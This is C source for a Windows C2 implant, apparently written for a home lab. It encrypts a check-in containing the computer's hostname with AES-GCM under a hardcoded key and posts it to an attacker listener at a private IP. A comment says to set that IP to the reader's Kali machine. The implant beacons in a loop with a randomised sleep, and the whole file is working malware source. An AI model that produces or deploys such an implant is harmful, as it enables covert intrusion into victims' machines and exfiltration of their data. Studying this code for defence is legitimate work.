#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <bcrypt.h>
#include <stdlib.h>
#include <time.h>
#include <stdint.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")

#define KEY_SIZE 32
#define NONCE_SIZE 12
#define TAG_SIZE 16

unsigned char KEY[32] = "0123456789abcdef0123456789abcdef";

// Helper for base64 encoding
const char b64chars[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
char* base64_encode(const unsigned char *data, size_t input_length) {
    size_t output_length = 4 * ((input_length + 2) / 3);
    char *encoded_data = malloc(output_length + 1);
    if (encoded_data == NULL) return NULL;
    for (size_t i = 0, j = 0; i < input_length;) {
        uint32_t octet_a = i < input_length ? (unsigned char)data[i++] : 0;
        uint32_t octet_b = i < input_length ? (unsigned char)data[i++] : 0;
        uint32_t octet_c = i < input_length ? (unsigned char)data[i++] : 0;
        uint32_t triple = (octet_a << 0x10) + (octet_b << 0x08) + octet_c;
        encoded_data[j++] = b64chars[(triple >> 3 * 6) & 0x3F];
        encoded_data[j++] = b64chars[(triple >> 2 * 6) & 0x3F];
        encoded_data[j++] = b64chars[(triple >> 1 * 6) & 0x3F];
        encoded_data[j++] = b64chars[(triple >> 0 * 6) & 0x3F];
    }
    for (size_t i = 0; i < (3 - input_length % 3) % 3; i++) encoded_data[output_length - 1 - i] = '=';
    encoded_data[output_length] = '\0';
    return encoded_data;
}

// Encrypts plaintext using AES-256-GCM and base64 encodes it
char* encrypt_aes_gcm(const char* plaintext) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status;
    
    // 1. Open Algorithm
    status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(status)) return NULL;
    
    // 2. Set GCM Mode
    status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    if (!BCRYPT_SUCCESS(status)) { BCryptCloseAlgorithmProvider(hAlg, 0); return NULL; }

    // 3. Generate Key
    status = BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, KEY, KEY_SIZE, 0);
    if (!BCRYPT_SUCCESS(status)) { BCryptCloseAlgorithmProvider(hAlg, 0); return NULL; }

    // 4. Setup Nonce and Auth Info
    unsigned char nonce[NONCE_SIZE];
    BCryptGenRandom(NULL, nonce, NONCE_SIZE, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    
    unsigned char tag[TAG_SIZE];
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = nonce;
    authInfo.cbNonce = NONCE_SIZE;
    authInfo.pbTag = tag;      // <--- THE FIX: Tell the API where to write the tag
    authInfo.cbTag = TAG_SIZE; // <--- THE FIX: Tell the API the size of the tag
    
    // 5. Encrypt
    ULONG ciphertextSize = 0;
    size_t ptLen = strlen(plaintext);
    unsigned char* ciphertext = malloc(ptLen + 16);
    
    status = BCryptEncrypt(hKey, (PUCHAR)plaintext, ptLen, &authInfo, NULL, 0, ciphertext, ptLen, &ciphertextSize, 0);
    if (!BCRYPT_SUCCESS(status)) {
        free(ciphertext);
        BCryptDestroyKey(hKey);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return NULL;
    }

    // 6. Combine Nonce + Ciphertext + Tag
    unsigned char* final_output = malloc(NONCE_SIZE + ciphertextSize + TAG_SIZE);
    memcpy(final_output, nonce, NONCE_SIZE);
    memcpy(final_output + NONCE_SIZE, ciphertext, ciphertextSize);
    memcpy(final_output + NONCE_SIZE + ciphertextSize, tag, TAG_SIZE);

    char* encoded = base64_encode(final_output, NONCE_SIZE + ciphertextSize + TAG_SIZE);

    // Cleanup
    free(ciphertext);
    free(final_output);
    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    return encoded;
}

void beacon() {
    HINTERNET hSession = WinHttpOpen(L"Agent/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    if (!hSession) return;

    // CHANGE THIS TO YOUR KALI IP
    HINTERNET hConnect = WinHttpConnect(hSession, L"192.168.56.103", 5000, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return; }

    // 1. Encrypted Check-in
    char json[512];
    char hostname[256]; DWORD size = sizeof(hostname);
    GetComputerNameA(hostname, &size);
    sprintf(json, "{\"id\":\"agent-001\",\"hostname\":\"%s\"}", hostname);
    
    char* enc_checkin = encrypt_aes_gcm(json);
    if (enc_checkin) {
        HINTERNET hReq = WinHttpOpenRequest(hConnect, L"POST", L"/api/checkin", NULL, NULL, NULL, 0);
        BOOL sent = WinHttpSendRequest(hReq, L"Content-Type: text/plain", -1, enc_checkin, strlen(enc_checkin), strlen(enc_checkin), 0);
        
        if (sent) {
            printf("[+] Check-in sent successfully!\n");
            WinHttpReceiveResponse(hReq, NULL);
        } else {
            printf("[-] Failed to send check-in. Error: %lu\n", GetLastError());
        }
        
        WinHttpCloseHandle(hReq);
        free(enc_checkin);
    } else {
        printf("[-] Encryption failed!\n");
    }

    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    // Allocate a console for debugging so you can see the printf output
    AllocConsole();
    freopen("CONOUT$", "w", stdout);
    
    printf("[*] Agent starting...\n");
    
    while (1) {
        beacon();
        int sleep_time = 20000 + (int)(rand() % 20000); // 20-40 seconds
        printf("[*] Sleeping for %d ms...\n", sleep_time);
        Sleep(sleep_time);
    }
    return 0;
}
